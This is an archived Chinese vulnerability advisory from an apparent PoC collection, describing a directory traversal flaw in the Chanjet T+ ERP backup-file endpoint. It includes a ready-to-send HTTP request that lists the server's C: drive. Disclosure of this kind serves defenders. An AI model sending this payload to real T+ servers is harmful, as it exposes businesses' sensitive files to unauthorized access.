---
title: 畅捷通T+ERP系统SelectBackupFileOnServer接口处存在目录遍历漏洞
cve: ''
severity: 高危
type: 目录遍历
vendor: 用友
product: ''
published: '2026-10-10'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2026-11816.html
biupoc_url: https://poc.biu.life/ti/6EEKjmDaLS421tHS-nsVVvTYCRkZ8e4dWKiQkjRYpmahYiRUzbBHqvaU69mMePXM_Sq90V5uJ_c3zO-U6HZiPBhdz9jFL6PykSA7SmLUdqHVc87VTh9RWQLnwgGPm5XucDV5YaxVa08
references:
- https://www.ddpoc.com/DVB-2026-11816.html
---

# 畅捷通T+ERP系统SelectBackupFileOnServer接口处存在目录遍历漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6EEKjmDaLS421tHS-nsVVvTYCRkZ8e4dWKiQkjRYpmahYiRUzbBHqvaU69mMePXM_Sq90V5uJ_c3zO-U6HZiPBhdz9jFL6PykSA7SmLUdqHVc87VTh9RWQLnwgGPm5XucDV5YaxVa08) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：目录遍历
- **收录日期**：2026-10-10
- **PoC 状态**：Public

## 描述

畅捷通信息技术股份有限公司（用友集团旗下成员企业），面向中小工贸、商贸企业，实现财务、进销存、库存、零售 POS、生产、往来账套一体化管理；支持门店 POS收银、异地分支机构访问，很多企业直接对公网暴露 80/8080 端口。TPlus备份管理接口SelectBackupFileOnServer的LoadTreeNode方法，未对传入的backpath路径参数做严格过滤，攻击者可指定服务器本地任意路径，遍历读取服务器磁盘目录、浏览备份文件、配置文件列表，配合其他接口可读取文件内容，造成服务器本地敏感信息泄露。

## PoC

```http
POST /tplus/ajaxpro/ASP.sm_setupaccount_versionupdate_selectbackupfileonserver_aspx,App_Web_selectbackupfileonserver.aspx.1cbd2a00.ashx?method=LoadTreeNode HTTP/1.1
Host: 
Content-Type: application/json

{"backpath":"c:"}
```

独立文件：[`pocs/2026/2026_畅捷通t-erp系统selectbackupfileonserver接口处存在目录遍历漏洞.http`](../../pocs/2026/2026_畅捷通t-erp系统selectbackupfileonserver接口处存在目录遍历漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2026-11816.html
